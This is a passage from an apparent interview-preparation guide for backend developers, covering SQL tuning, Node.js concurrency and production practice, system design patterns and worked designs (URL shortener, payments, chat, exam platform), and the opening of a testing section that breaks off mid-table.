> 🗣️ **How I optimise a slow SQL Server query:** "I look at the actual execution plan and logical reads. Usually it's a scan or key lookup, so I add or adjust a **covering index**, and make predicates **SARGable** (no functions on columns, no leading wildcards). I select only needed columns instead of `SELECT *`, filter early, replace cursors and row-by-row loops with **set-based** queries, check for **parameter sniffing** and stale statistics, and paginate with OFFSET/FETCH or keyset pagination. Then I compare logical reads before and after."

### Connection pooling 🏊

Opening a DB connection is **expensive** (TCP + TLS + auth). A pool keeps connections open and **reuses** them.

```js
const sql = require('mssql');
const pool = new sql.ConnectionPool({
  server: process.env.DB_HOST, database: 'App', user: '...', password: process.env.DB_PASS,
  pool: { max: 10, min: 0, idleTimeoutMillis: 30000 },
  options: { encrypt: true },
});
const poolConnect = pool.connect();   // ONCE at startup, reuse everywhere
```

| Pool too small | Pool too big |
|---|---|
| requests queue waiting for a connection | overloads the DB; (instances × pool size) can exceed DB max connections |

### SQL vs NoSQL: choosing 🤔

| Choose **SQL** when | Choose **NoSQL (MongoDB)** when |
|---|---|
| data is relational with many joins | data is document-shaped / nested |
| strong consistency, multi-row transactions (payments, accounting) | schema changes often |
| complex reporting, ad-hoc queries | very high write volume, horizontal scale |
| well-defined, stable schema | flexible attributes per record (product catalog) |

> 🗣️ "It depends on access patterns, consistency needs and scale. For an exam platform, I'd keep payments, enrolments and results in SQL for ACID guarantees, and could put flexible content like question banks or activity logs in a document store."

### ✅ Key takeaways

- INNER = matches only; LEFT = all left rows. Anti-join = LEFT JOIN … WHERE right IS NULL.
- WHERE filters rows, HAVING filters groups.
- Nth highest → **DENSE_RANK**. Per-group top → `PARTITION BY`.
- One clustered index (the table), many non-clustered; covering indexes avoid key lookups.
- Keep predicates **SARGable**. Read the actual execution plan.
- ACID; READ COMMITTED is the default; deadlocks → same order, short transactions, retry.

[⬆ Back to contents](#-contents)

---

# Part 10: Production & Scale

## 24. Node.js: Advanced & Production

> **In one line:** the senior Node questions are about **concurrency, CPU work, scaling, failures and memory**: what happens under real load.

🧪 **Practice:** `17-node-advanced/`  ·  📌 **Why here:** Scaling, caching, queues and slow-API fixes need Node, APIs and databases first.

### How does one thread handle 10,000 requests? 🧵

Most of a request's time is **waiting** (for the database, disk, another API). Node never sits idle while it waits.

```
Request 1 ─▶ JS: validate, call DB ──▶ (waiting... handed to OS/libuv)
Request 2 ─▶ JS: validate, call DB ──▶ (waiting...)
Request 3 ─▶ ...
         ◀── DB answers request 1 → callback queued → event loop runs it → response sent
```

| Part | Job |
|---|---|
| **V8** | runs your JavaScript on the main thread |
| **Event loop** (libuv) | picks the next ready callback and runs it |
| **OS async I/O** (epoll/kqueue/IOCP) | **network** sockets: no threads needed, the OS notifies Node |
| **libuv thread pool** (default 4) | work the OS can't do async: `fs`, `dns.lookup`, `crypto.pbkdf2/scrypt`, `zlib` |

> 🗣️ **Interview answer (memorise this):** "Node runs JavaScript on one thread, but it doesn't wait for I/O. When a request needs the database or a file, Node hands that work to the operating system or libuv's thread pool and moves on to the next request. When the I/O completes, its callback is queued, and the event loop runs it on the main thread. Network I/O uses the OS's non-blocking sockets, and things like file system and crypto use the thread pool, 4 threads by default. So one thread can juggle thousands of connections, **as long as no single request does heavy CPU work**."

### What happens when a CPU-intensive task runs? 🔥

```js
app.get('/report', (req, res) => {
  const result = heavyCalculation(); // takes 5 seconds of pure CPU
  res.json(result);
});
```

The **event loop is blocked** for 5 seconds:
- ❌ **every other request waits**, even simple `/health` checks
- ❌ timers fire late, sockets time out
- ❌ load balancers may mark the server dead

Examples of CPU-heavy work: image/video processing, PDF generation, big JSON parsing, sorting huge arrays, `bcrypt` with a high cost, regex on huge strings, sync crypto.

#### Fixes

| Fix | When |
|---|---|
| **Worker Threads** | CPU work inside the same app (image resize, parsing) |
| **Job queue** (BullMQ + Redis) | work can be done later (send reports by email, generate PDFs) |
| **Child process / separate service** | different language/tool (ffmpeg, Python ML) |
| **Split into chunks** with `setImmediate` | long loops that can yield between chunks |
| Use **async** APIs | `fs.readFile`, not `fs.readFileSync`; `crypto.pbkdf2`, not `pbkdf2Sync` |

### Worker Threads vs Cluster vs Child Process ⚖️

| | **Worker Threads** | **Cluster** | **Child Process** |
|---|---|---|---|
| What | extra **threads** in the same process | many **copies** of your app (processes) | runs **another program** |
| Memory | shared possible (`SharedArrayBuffer`) | separate per process | separate |
| Communication | `postMessage`, fast | IPC | stdin/stdout, IPC |
| Purpose | **CPU-heavy tasks** | **use all CPU cores** for handling requests | run scripts/binaries (ffmpeg, python) |
| Crash impact | can crash the process if unhandled | one worker dies, others continue | isolated |

```js
// Worker thread
const { Worker } = require('node:worker_threads');
function runHeavy(data) {
  return new Promise((resolve, reject) => {
    const w = new Worker('./heavy.js', { workerData: data });
    w.on('message', resolve);
    w.on('error', reject);
  });
}

// heavy.js
const { parentPort, workerData } = require('node:worker_threads');
parentPort.postMessage(doHeavyMath(workerData));
```

```js
// Cluster: one worker per CPU core sharing port 3000
const cluster = require('node:cluster');
const os = require('node:os');

if (cluster.isPrimary) {
  os.cpus().forEach(() => cluster.fork());
  cluster.on('exit', () => cluster.fork());   // restart a dead worker
} else {
  require('./server');                         // app.listen(3000)
}
```

```js
// Child process
const { spawn, exec } = require('node:child_process');
spawn('ffmpeg', ['-i', 'in.mp4', 'out.webm']);   // streams output, good for big output
exec('ls -la', (err, stdout) => {});              // buffers output, small commands only
```

> 💡 In production, **PM2** (`pm2 start app.js -i max`) or **Kubernetes/ECS replicas** usually replace hand-written cluster code.

### Handling 10,000 concurrent API requests 📈

Answer as a **checklist from code to infrastructure**:

| Level | What to do |
|---|---|
| **Code** | fully async I/O, no sync calls, no CPU-heavy work in handlers, stream large responses |
| **Database** | indexes, **connection pooling**, only select needed fields, pagination |
| **Caching** | Redis for hot data, HTTP caching, CDN for static files |
| **Process** | cluster / PM2 to use every CPU core |
| **Horizontal scaling** | many instances behind a **load balancer** (Nginx, AWS ALB); keep servers **stateless** (sessions in Redis, files in S3) |
| **Protection** | **rate limiting**, request timeouts, body size limits |
| **Offloading** | queues (BullMQ, SQS, RabbitMQ) for slow work; respond `202 Accepted` |
| **Observe** | load-test (k6, autocannon, Artillery), monitor p95/p99 latency, CPU, memory, event-loop lag |

### Improving a slow API 🐢 → 🚀

**Step 1: measure. Never guess.**

```
Request timeline (example)
├─ auth middleware      5 ms
├─ DB query #1        900 ms   ← the problem
├─ external API call  300 ms
└─ JSON serialise      20 ms
```

Tools: logs with timings, APM (Datadog, New Relic, Elastic APM), `EXPLAIN` / `.explain()` on queries, `clinic.js`, `--inspect` + Chrome DevTools profiler.

**Step 2: fix the biggest cost first.**

| Problem | Fix |
|---|---|
| Slow query | add the right **index**, avoid `SELECT *`, fix N+1 queries |
| **N+1 queries** | one query per item in a loop → batch with `IN (...)`, `$in`, join, or `populate` |
| Sequential awaits that don't depend on each other | `Promise.all` |
| Same data fetched repeatedly | **cache** (Redis, in-memory with TTL) |
| Huge responses | pagination, select fields, gzip/brotli compression |
| Slow external API | cache, timeout, run in background, circuit breaker |
| Heavy work in request | move to a queue/worker |

```js
// ❌ 3 sequential waits: 300 + 300 + 300 ms
const user = await getUser(id);
const orders = await getOrders(id);
const prefs = await getPrefs(id);

// ✅ parallel: ~300 ms
const [user, orders, prefs] = await Promise.all([getUser(id), getOrders(id), getPrefs(id)]);
```

### Caching with Redis 🧠

**Cache-aside** (the most common pattern):

```
1. Look in Redis → hit? return it
2. Miss → read from DB → save in Redis with a TTL → return it
3. On update → write to DB → DELETE the cache key
```

```js
async function getProduct(id) {
  const key = `product:${id}`;
  const cached = await redis.get(key);
  if (cached) return JSON.parse(cached);

  const product = await Product.findById(id).lean();
  await redis.set(key, JSON.stringify(product), 'EX', 300); // 5 min TTL
  return product;
}

async function updateProduct(id, data) {
  await Product.updateOne({ _id: id }, data);
  await redis.del(`product:${id}`);  // invalidate
}
```

| Strategy | How | Trade-off |
|---|---|---|
| **Cache-aside** | app reads cache, falls back to DB | simple; first request is slow |
| Write-through | write to cache and DB together | cache always fresh; slower writes |
| Write-behind | write to cache, DB later | fast writes; risk of data loss |

| Problem | Meaning | Fix |
|---|---|---|
| **Stale data** | cache not updated after a write | delete on write + TTL |
| **Cache stampede** | key expires, 1000 requests hit the DB at once | lock / single-flight, random TTL jitter |
| **Cache penetration** | requests for keys that don't exist | cache "null" briefly |

Redis is also used for: sessions, rate limiting counters, queues (BullMQ), pub/sub, leaderboards (sorted sets), distributed locks.

### Rate limiting 🚦

Limits how many requests a client can make in a time window. Protects against brute force, abuse and overload.

```js
const rateLimit = require('express-rate-limit');
app.use('/api/auth/login', rateLimit({ windowMs: 15 * 60 * 1000, max: 5 })); // 5 tries per 15 min
```

| Algorithm | Idea |
|---|---|
| **Fixed window** | count per minute; simple, but bursts at window edges |
| **Sliding window** | smooths the edges |
| **Token bucket** | bucket refills at a steady rate; each request takes a token; allows short bursts |
| Leaky bucket | requests leave at a fixed rate |

> ⚠️ With **many servers**, the counter must live in **Redis** (shared), not in each server's memory. Respond with **`429 Too Many Requests`** and a `Retry-After` header.

### Background jobs & queues 📬

Don't make the user wait for slow work. Put it on a queue, respond immediately.

```
API ──add job──▶ Queue (Redis/SQS) ──▶ Worker process(es) ──▶ send email / make PDF / resize image
 │
 └─▶ responds 202 Accepted { jobId }
```

```js
// BullMQ
const { Queue, Worker } = require('bullmq');
const emailQueue = new Queue('email', { connection });

await emailQueue.add('welcome', { userId }, { attempts: 3, backoff: { type: 'exponential', delay: 1000 } });

new Worker('email', async job => sendWelcomeEmail(job.data.userId), { connection });
```

Queue features to mention: **retries with backoff**, **dead-letter queue** (jobs that keep failing), delayed/scheduled jobs, priorities, concurrency, idempotent workers.

### Error handling & unhandled rejections 🧯

| Error kind | Example | Handle with |
|---|---|---|
| Operational (expected) | invalid input, DB down, 404 | return proper status codes, retry |
| Programmer (bug) | `undefined.x`, wrong logic | fix the code; crash and restart |

```js
process.on('unhandledRejection', (reason) => {
  logger.error({ reason }, 'Unhandled rejection');
  throw reason;  // turn it into an uncaughtException
});

process.on('uncaughtException', (err) => {
  logger.fatal(err, 'Uncaught exception, shutting down');
  process.exit(1); // state may be corrupt: exit and let PM2/Docker/K8s restart
});
```

> 💡 Since **Node 15**, an unhandled promise rejection **crashes the process** by default. Always `await` inside `try/catch` or add `.catch()`.

### Graceful shutdown 🛑

When deploying or scaling down, the platform sends **`SIGTERM`**. Don't drop in-flight requests.

```js
const server = app.listen(3000);

async function shutdown(signal) {
  console.log(`${signal} received, closing...`);
  server.close(async () => {          // 1. stop accepting new connections, finish current ones
    await mongoose.connection.close(); // 2. close DB / Redis / queues
    await redis.quit();
    process.exit(0);                   // 3. exit cleanly
  });
  setTimeout(() => process.exit(1), 10_000).unref(); // 4. force exit if it hangs
}

process.on('SIGTERM', shutdown);
process.on('SIGINT', shutdown);   // Ctrl+C
```

### Memory management & leaks 🚰

V8 heap: **young generation** (new, short-lived objects, cleaned often) + **old generation** (survivors). Garbage collection = **mark-and-sweep**: anything unreachable from the roots is freed.

| Common leak | Example |
|---|---|
| Global caches that grow forever | `const cache = {}` with no limit or TTL → use LRU/TTL |
| Event listeners never removed | `emitter.on(...)` on every request (warning: "MaxListenersExceededWarning") |
| Timers not cleared | `setInterval` holding references |
| Closures holding big objects | a callback keeps a huge array alive |
| Unbounded arrays/queues | logs pushed into an array |

**How to find it:** watch `process.memoryUsage().heapUsed` grow over time → take **heap snapshots** (`node --inspect`, Chrome DevTools) → compare two snapshots → look at what keeps growing. Tools: `clinic heapprofiler`, APM.

```bash
node --max-old-space-size=4096 app.js   # raise heap limit (MB); a band-aid, not a fix
```

### Performance monitoring 📊

| Metric | Why |
|---|---|
| Latency **p50 / p95 / p99** | averages hide slow requests |
| Throughput (req/s), error rate | basic health |
| **Event-loop lag** | high lag = something is blocking |
| CPU, memory (heap) | leaks, CPU-heavy code |
| DB query times, pool usage | the usual bottleneck |

Tools: PM2 monitoring, Prometheus + Grafana, Datadog/New Relic, AWS CloudWatch, OpenTelemetry for tracing across services. Use **structured logging** (`pino`, `winston`) with a **request id** on each log line.

```js
const { monitorEventLoopDelay } = require('node:perf_hooks');
const h = monitorEventLoopDelay(); h.enable();
setInterval(() => console.log('loop p99 ms', h.percentile(99) / 1e6), 10_000);
```

### File system & streams in practice 📁

```js
const fs = require('node:fs/promises');
const data = await fs.readFile('a.txt', 'utf8');   // whole file into memory: fine for small files
await fs.writeFile('b.txt', data);

// Big file: stream it (constant memory)
const { pipeline } = require('node:stream/promises');
const zlib = require('node:zlib');
await pipeline(
  require('node:fs').createReadStream('huge.log'),
  zlib.createGzip(),
  require('node:fs').createWriteStream('huge.log.gz'),
);

// Stream a file to an HTTP response
app.get('/download', (req, res) => require('node:fs').createReadStream('big.pdf').pipe(res));
```

| Stream type | Example |
|---|---|
| Readable | `fs.createReadStream`, `req` |
| Writable | `fs.createWriteStream`, `res` |
| Duplex | TCP socket |
| Transform | `zlib.createGzip()` |

**Backpressure:** when the writer is slower than the reader, `pipe`/`pipeline` pauses the reader automatically, so memory stays flat. Prefer `pipeline` (it also handles errors and cleanup).

### ✅ Key takeaways

- One thread works because requests mostly **wait**; I/O goes to the OS or thread pool.
- CPU work **blocks everyone** → worker threads, queues or separate services.
- Worker threads = CPU tasks; Cluster = use all cores; Child process = run other programs.
- Scale: stateless servers + load balancer + Redis + queues + rate limiting.
- Slow API: **measure**, then fix queries, N+1, sequential awaits, caching.
- Handle `SIGTERM` gracefully; crash and restart on programmer errors.

[⬆ Back to contents](#-contents)

---

## 25. System Design & Architecture

> **In one line:** system design is about **trade-offs**: scale, availability, consistency, cost. There's no single right answer, only a well-reasoned one.

🧪 **Practice:** `23-system-design/`  ·  📌 **Why here:** Combines everything: APIs, auth, databases, caching, queues and scaling.

### How to answer ANY design question 🧭

Use this structure every time (about 35–45 minutes):

| Step | What to say | Time |
|---|---|---|
| 1. **Requirements** | functional (what it does) + non-functional (scale, latency, availability, consistency) | 5 min |
| 2. **Estimates** | users, requests/sec, storage, read:write ratio | 3 min |
| 3. **API** | main endpoints | 3 min |
| 4. **Data model** | tables/collections, choice of DB | 5 min |
| 5. **High-level design** | boxes: client → LB → services → DB/cache/queue | 10 min |
| 6. **Deep dive** | the hardest part (bottleneck, scaling, failure) | 10 min |
| 7. **Trade-offs** | what you'd improve, what could fail | 3 min |

**Quick numbers:** 1 day ≈ **86,400 s ≈ 10⁵ s**. 1 million requests/day ≈ **12 req/s** average (peak ≈ 2–3× more).

### Monolith vs microservices 🏢

| | Monolith | Microservices |
|---|---|---|
| Structure | one codebase, one deploy | many small services, each owns its data |
| Pros | simple to build, test, deploy, debug; no network calls between parts | independent deploys & scaling, team autonomy, fault isolation, tech freedom |
| Cons | big codebase, scale everything together, one bug can take all down | network failures, distributed data, complex ops, tracing, eventual consistency |
| When | startups, small teams, early product | large teams, clear domain boundaries, different scaling needs |

> 🗣️ "I'd start with a **modular monolith** (clean modules: auth, courses, payments) and split out a service only when there's a real reason: a part needs independent scaling, or a team needs to deploy independently."

### Scaling: vertical vs horizontal 📈

| Vertical (scale up) | Horizontal (scale out) |
|---|---|
| bigger machine (more CPU/RAM) | **more machines** behind a load balancer |
| simple, no code change | needs **stateless** servers |
| has a hard limit, single point of failure | near-unlimited, fault tolerant |

**Making servers stateless:** sessions → Redis/JWT, uploaded files → S3, cache → Redis, scheduled jobs → one scheduler / queue.

### Load balancer & reverse proxy ⚖️

```
Users ──▶ DNS ──▶ CDN ──▶ Load Balancer ──▶ App server 1
                                       ├──▶ App server 2
                                       └──▶ App server 3
```

| Load-balancing algorithm | |
|---|---|
| Round robin | in turn |
| Least connections | to the least busy server |
| IP hash / sticky sessions | same user → same server (WebSockets) |
| Weighted | bigger servers get more |

| L4 (transport) | L7 (application) |
|---|---|
| routes by IP/port, very fast | routes by URL, headers, cookies (`/api` → API, `/` → frontend) |

**Health checks** remove dead servers automatically.

**Reverse proxy** (Nginx) sits in front of servers: TLS termination, compression, caching, serving static files, rate limiting, routing. A load balancer is a kind of reverse proxy.

### Caching strategies & CDN 🧠

**Where caches live:** browser → **CDN** → API gateway → **app (Redis)** → DB buffer cache.

| Strategy | How |
|---|---|
| **Cache-aside** ⭐ | read: cache → miss → DB → fill cache. Write: DB, then **delete** the key |
| Read-through | the cache itself loads from DB |
| Write-through | write to cache + DB together |
| Write-behind | write to cache, flush to DB later (fast, risky) |

| Eviction | |
|---|---|
| **LRU** | remove least recently used |
| LFU | least frequently used |
| TTL | expire after time |

**CDN:** servers around the world cache **static content** (JS, CSS, images, videos) near users → lower latency, less load on your servers. Examples: CloudFront, Cloudflare. Invalidate with **versioned file names** (`app.3f2a.js`).

> 🧠 "There are only two hard things in computer science: cache invalidation and naming things."

### Database replication & sharding 🗄️

| | Replication | Sharding (partitioning) |
|---|---|---|
| Idea | **copies** of the same data | **split** data across servers |
| Solves | availability, **read** scaling | **write** scaling, data too big |
| Setup | primary (writes) + replicas (reads) | each shard holds part of the data (by shard key) |
| Problem | **replication lag** → stale reads | cross-shard queries/joins, rebalancing, hot shards |

**Read-your-own-writes:** after a user updates their profile, read it from the **primary** (or the cache) so they don't see stale data from a lagging replica.

### Message queues & event-driven architecture 📬

```
Order Service ──"OrderPlaced"──▶ [ Queue / Event bus ] ──▶ Email Service
                                                    ├──▶ Inventory Service
                                                    └──▶ Analytics Service
```

| Benefit | |
|---|---|
| **Decoupling** | the producer doesn't know or wait for the consumers |
| **Load levelling** | spikes go into the queue; workers process at their own pace |
| **Reliability** | messages persist; failed ones retry → **dead-letter queue** |
| Async | respond fast, do the slow work later |

| Tool | Type | Use |
|---|---|---|
| **BullMQ** (Redis) | job queue | Node background jobs |
| **RabbitMQ** | message broker | task queues, routing |
| **AWS SQS / SNS** | queue / pub-sub | managed, serverless |
| **Kafka** | distributed **log** | very high throughput event streaming, replay, analytics |

| Queue (point-to-point) | Pub/Sub |
|---|---|
| each message → **one** consumer | each message → **all** subscribers |

**Delivery guarantees:** at-most-once, **at-least-once** (most common → consumers must be **idempotent**), exactly-once (hard/expensive).

### CAP theorem, ACID vs BASE, consistency ⚖️

**CAP:** during a **network partition (P)**, a distributed system must choose:
- **C**onsistency: everyone sees the latest data (or gets an error), or
- **A**vailability: everyone gets an answer (maybe stale).

| CP | AP |
|---|---|
| bank balances, inventory, bookings | social feeds, likes, view counts |
| MongoDB (majority), HBase | Cassandra, DynamoDB (default) |

| ACID (SQL) | BASE (many NoSQL) |
|---|---|
| Atomic, Consistent, Isolated, Durable | **B**asically **A**vailable, **S**oft state, **E**ventual consistency |
| strong consistency | high availability and scale |

**Eventual consistency:** replicas converge "soon" (ms–seconds). Fine for likes; not fine for a payment balance.

### Rate limiting, circuit breaker, retries, timeouts 🛡️

**Rate limiting:** token bucket / sliding window, counters in **Redis**, return `429`. Limit per user, IP and API key; stricter for login/OTP.

**Timeouts:** every outgoing call needs one. Without it, slow dependencies pile up requests until you run out of memory/connections.

**Retries:** only transient errors, **exponential backoff + jitter**, max attempts, idempotent operations only.

**Circuit breaker:** stops calling a service that keeps failing.

```
CLOSED ──(failures > threshold)──▶ OPEN ──(after cooldown)──▶ HALF-OPEN
  ▲   normal calls               fail fast,          let 1 test call through
  └────────────────(test succeeds)──────────────────────┘   (fails → OPEN again)
```

```js
const CircuitBreaker = require('opossum');
const breaker = new CircuitBreaker(callPaymentApi, { timeout: 3000, errorThresholdPercentage: 50, resetTimeout: 30000 });
breaker.fallback(() => ({ status: 'pending', message: 'Payment service busy, we will confirm shortly' }));
const result = await breaker.fire(order);
```

**Bulkhead:** isolate resources (separate pools per dependency) so one failing dependency can't sink everything.

### Idempotency 🔁

Doing an operation **twice has the same effect as once**. Essential with retries, queues (at-least-once) and webhooks.

- Client sends an **Idempotency-Key**; the server stores key → result.
- **Unique constraints** (payment reference, event id).
- Consumers record **processed message ids**.
- Prefer "set status = PAID" over "add 100 to balance".

### API Gateway 🚪

A single entry point in front of microservices.

```
Client ──▶ API Gateway ──▶ /users   → User Service
           (auth, rate   ──▶ /orders  → Order Service
            limit, logs) ──▶ /payments → Payment Service
```

Responsibilities: routing, **authentication**, rate limiting, request/response transformation, aggregation, SSL, logging, caching. Examples: **AWS API Gateway**, Kong, Nginx, Apigee.

### Data consistency across services: Saga pattern 🔗

In microservices, each service has **its own database** → no single transaction across them.

**Saga:** a sequence of local transactions; if one fails, run **compensating actions** to undo the earlier steps.

```
Order: CREATED → Payment: CHARGED → Inventory: RESERVED → Order: CONFIRMED
                                        ✗ fails
               ← Payment: REFUND (compensate) ← Order: CANCELLED
```

| Choreography | Orchestration |
|---|---|
| services react to each other's events | a central **orchestrator** tells each service what to do |
| no central point, harder to follow | easier to understand and monitor (AWS Step Functions, Temporal) |

**Transactional outbox:** to save data **and** publish an event reliably, write both the row and an "outbox" event in **the same DB transaction**; a separate process publishes outbox events to the queue. Avoids "DB updated but event lost".

> 🗣️ "I avoid distributed transactions (2PC). I use sagas with compensating actions, the outbox pattern for reliable events, idempotent consumers, and accept eventual consistency where the business allows it."

### Handling an unavailable external API 🔌

> 🗣️ "I assume it **will** fail:
> 1. **Timeouts** on every call.
> 2. **Retries** with exponential backoff + jitter for transient errors.
> 3. A **circuit breaker** so we fail fast instead of piling up requests.
> 4. A **fallback**: cached last-known data, a default, or a 'pending' state.
> 5. **Queue** the work so it completes when the API recovers (e.g. send SMS later).
> 6. **Idempotency keys** so retries don't double-charge.
> 7. **Monitoring & alerts** on error rate and latency, plus a status shown to users if needed."

### Designing for 1 million users / scaling a Node app 🌍

**Evolution path (say it as a story):**

```
1. Single server: Node + DB
2. Separate DB server; add indexes
3. Multiple Node instances (PM2 cluster) behind Nginx/ALB; stateless (JWT/Redis sessions)
4. Redis cache for hot reads; CDN for static assets and images (S3 + CloudFront)
5. DB read replicas; connection pooling
6. Queues + workers for emails, reports, image processing
7. Auto-scaling groups / containers (ECS/K8s); multi-AZ for availability
8. Shard the DB / split services if a part outgrows the rest
9. Monitoring: logs, metrics, tracing, alerts
```

1 million users ≠ 1 million concurrent. Estimate: 1M users, 10% daily active = 100k DAU × 20 requests = 2M req/day ≈ **25 req/s avg, ~100 req/s peak**: a few instances handle that. Capacity problems usually come from the **database** first.

### Design: URL shortener (Bitly) 🔗

**Requirements:** shorten a URL, redirect fast, optional custom alias + expiry, analytics. Reads ≫ writes (100:1).

**Estimates:** 100M new URLs/month ≈ 40/s writes, ~4,000/s reads. 5 years ≈ 6B URLs × ~500 B ≈ 3 TB.

**API:**
```
POST /api/urls { longUrl, customAlias?, expiresAt? }  → { shortUrl }
GET  /:code  → 301/302 redirect
```

**Generating the short code** (7 chars of base62 `[a-zA-Z0-9]` → 62⁷ ≈ **3.5 trillion**):

| Option | Pros | Cons |
|---|---|---|
| **Counter + base62** (unique id from DB sequence / Redis `INCR` / ranges per server) ⭐ | no collisions, short | predictable, needs coordination (give each server a **range** of ids) |
| Hash (MD5 of URL) → first 7 chars | same URL → same code | collisions → check + retry |
| Random 7 chars | simple | collision check needed |

**Design:**
```
Client → LB → App → Redis cache (code → longUrl) → miss → DB (key-value: code, longUrl, userId, expiresAt)
                └─▶ click event → queue → analytics workers
```

- **301** (permanent): browsers cache it, less load, but you **lose analytics**. **302**: every click hits you → analytics. Bitly-like services use 302 for tracking.
- Cache hot codes in Redis (80/20 rule); DB: DynamoDB/Cassandra/MongoDB (simple key lookups, huge scale).
- Abuse: rate limiting, malware URL checks.

### Design: notification system 🔔

**Requirements:** send email, SMS, push, in-app; templates; user preferences; scheduling; retries; no duplicates.

```
Services ──▶ Notification API ──▶ validate + check user preferences + rate limit
                                       │
                                       ▼
                          Queue (per channel: email / sms / push)
                                       │
              ┌────────────────────────┼─────────────────────┐
              ▼                        ▼                     ▼
        Email workers            SMS workers           Push workers
        (SES/SendGrid)           (Twilio/SNS)          (FCM/APNs)
              │ failure → retry with backoff → dead-letter queue
              ▼
        Notification log DB (status: queued/sent/failed/read)
        In-app: WebSocket / SSE to online users + stored for later
```

Key points: **separate queues per channel** (an SMS outage doesn't block emails), **idempotency key** per notification, **templates** with variables, **user preferences & quiet hours**, provider **failover**, priority (OTP > marketing), batching/digests.

### Design: login & authentication system 🔐

```
Client → API Gateway (rate limit) → Auth Service
                                     ├─ Users DB (email, bcrypt hash, MFA secret, status)
                                     ├─ Redis (refresh tokens / sessions, OTPs with TTL, login attempt counters)
                                     └─ Email/SMS (verification, OTP, reset links)
```

Flows to mention:
- **Sign-up** → hash password (bcrypt) → verify email (signed, expiring token).
- **Login** → check hash → issue **short access JWT + rotating refresh token** (HttpOnly cookie) → store refresh token hash.
- **MFA** (TOTP/OTP), **account lockout** after N failures, CAPTCHA.
- **Forgot password** → single-use, short-expiry token; invalidate all sessions after reset.
- **Logout everywhere** → delete refresh tokens.
- **OAuth/SSO** for Google/Microsoft login.
- Other services verify JWTs with the **public key** (RS256) → no call to the auth service on every request.

### Design: file upload service 📤

```
1. Client → API: "I want to upload video.mp4 (2 GB)"
2. API → creates DB record (status: PENDING) → returns a PRE-SIGNED S3 URL (multipart for large files)
3. Client → uploads DIRECTLY to S3 (parallel chunks, resumable)
4. S3 event → queue → worker: virus scan, validate type, thumbnails, compress/transcode
5. Worker → DB status: READY → notify client (WebSocket/poll)
6. Files served via CDN (CloudFront) with signed URLs for private files
```

Why pre-signed URLs: the file **never passes through your Node server** (no memory/bandwidth bottleneck). Limit size/type in the pre-signed policy.

### Design: payment processing 💳

```
Client → Order Service: create order (status: PENDING, amount from SERVER prices)
       → Payment Gateway (Razorpay/Stripe) order created with idempotency key
Client → pays on the gateway's page/SDK
Gateway → WEBHOOK → Payment Service: verify signature → idempotent update → order PAID → event
Client → "verify" call also checks status with the gateway (never trust the client's "success")
Reconciliation job → nightly compare gateway records with your DB
```

Must-mentions: **never trust amounts from the client**, **idempotency keys**, **verify webhook signatures**, handle **duplicate/late webhooks**, a **state machine** (`PENDING → AUTHORIZED → CAPTURED → REFUNDED / FAILED`), store money as **integers (paise/cents)** or DECIMAL (never float), **ACID DB** for the ledger, **reconciliation**, PCI compliance (never store card numbers; the gateway tokenises them).

### Design: real-time chat / WhatsApp-like 💬

**Requirements:** 1-to-1 and group chat, online status, delivered/read receipts, offline delivery, media, history.

```
Client ⇄ WebSocket servers (stateful connections, many instances)
            │  which server holds user X? → Redis (userId → serverId) / pub-sub
            ▼
       Chat Service → Message store (Cassandra/MongoDB, partitioned by conversationId, sorted by time)
            │
            ├─ recipient online  → route to their WS server → deliver → "delivered" receipt
            └─ recipient offline → store + PUSH notification (FCM/APNs) → deliver on reconnect
Media → S3 + CDN (send only the link in the message)
```

Points: **WebSockets** + heartbeat for presence, **message ids generated by the client** (dedupe on retry), per-conversation ordering (sequence numbers), **Redis pub/sub or Kafka** between WS servers, **sticky sessions**, group fan-out (write once, deliver to N members), end-to-end encryption (Signal protocol) if asked.

### Design: e-commerce application 🛒

| Service | Owns | Notes |
|---|---|---|
| Catalog | products, categories | read-heavy → cache + CDN; search via **Elasticsearch** |
| Cart | carts | Redis (fast, TTL) |
| Order | orders | SQL, state machine |
| Inventory | stock | **atomic decrement** / reservation with expiry to prevent overselling |
| Payment | payments | idempotency, webhooks |
| Notification | emails/SMS | queue |

**Flash sale / overselling:** atomic `UPDATE ... SET stock = stock - 1 WHERE stock > 0`, or Redis `DECR`, plus a queue to smooth traffic, and **reserve stock for 10 minutes** during checkout. Checkout = **saga**: reserve stock → pay → confirm (compensate on failure).

### Design: video streaming platform 🎬

```
Upload → S3 (raw) → queue → TRANSCODING workers (FFmpeg) → many resolutions (240p…4K)
        → split into 2–10 s segments + manifest (HLS .m3u8 / DASH) → S3 → CDN
Player → downloads the manifest → ADAPTIVE BITRATE: switches quality as bandwidth changes
Metadata (title, views, likes) → DB + cache;  view counts → aggregated asynchronously
```

Key ideas: **transcoding pipeline** (async, parallel per chunk), **adaptive bitrate streaming**, **CDN** does almost all of the serving, signed URLs/DRM for paid content, resumable uploads.

### Design: scalable examination platform 📝

Very relevant to ed-tech projects. Hard parts: **everyone starts at the same time** (spike), answers must **never be lost**, timers must be fair, and cheating must be limited.

```
Before exam: pre-generate papers → cache in Redis/CDN; pre-scale servers (scheduled auto-scaling)
Start:       "start exam" → server records startTime (server clock is the truth)
During:      autosave answers every N seconds / on change → API → Redis (fast) → queue → DB (durable)
             client also keeps answers in localStorage → resync after network drops
Submit:      idempotent submit (attemptId); auto-submit at server deadline even if client is offline
After:       evaluation workers via queue (MCQ auto-scored; subjective → manual) → results
```

| Concern | Solution |
|---|---|
| 50k students start at 10:00 | pre-warm/auto-scale, serve papers from cache/CDN, stagger heavy ops, queue writes |
| Lost answers | autosave + local backup + idempotent upserts `(attemptId, questionId)` |
| Timer cheating | **server-side** start time and deadline |
| Cheating | randomise question/option order per student, one active session per user, tab-switch logging |
| Results load | precompute ranks asynchronously; cache leaderboards (Redis sorted sets) |

### ✅ Key takeaways

- Always: requirements → estimates → API → data → diagram → deep dive → trade-offs.
- Stateless app servers + load balancer + cache + queue + replicas = most scaling answers.
- Replication = copies (availability); sharding = splitting (scale).
- Failures: timeouts, retries with backoff, circuit breaker, fallback, idempotency.
- Across services: sagas + outbox + idempotent consumers + eventual consistency.
- Say the **trade-off** for every choice you make.

[⬆ Back to contents](#-contents)

---

## 26. Testing & Code Quality

> **In one line:** tests give you **confidence to change code**. Clean code and good design make that change **cheap**.

🧪 **Practice:** `25-testing-quality/`  ·  📌 **Why here:** Testing React, Express and services assumes you know all three.

### Types of tests: the pyramid 🔺

```
          /\        E2E (few): whole app in a real browser       slow, brittle, most realistic
         /  \
        /----\      Integration (some): API + DB, components together
       /      \
      /--------\    Unit (many): one function/component, dependencies mocked   fast, cheap
```

| | Unit | Integration | End-to-end (E2E) |
|---|---|---|---|
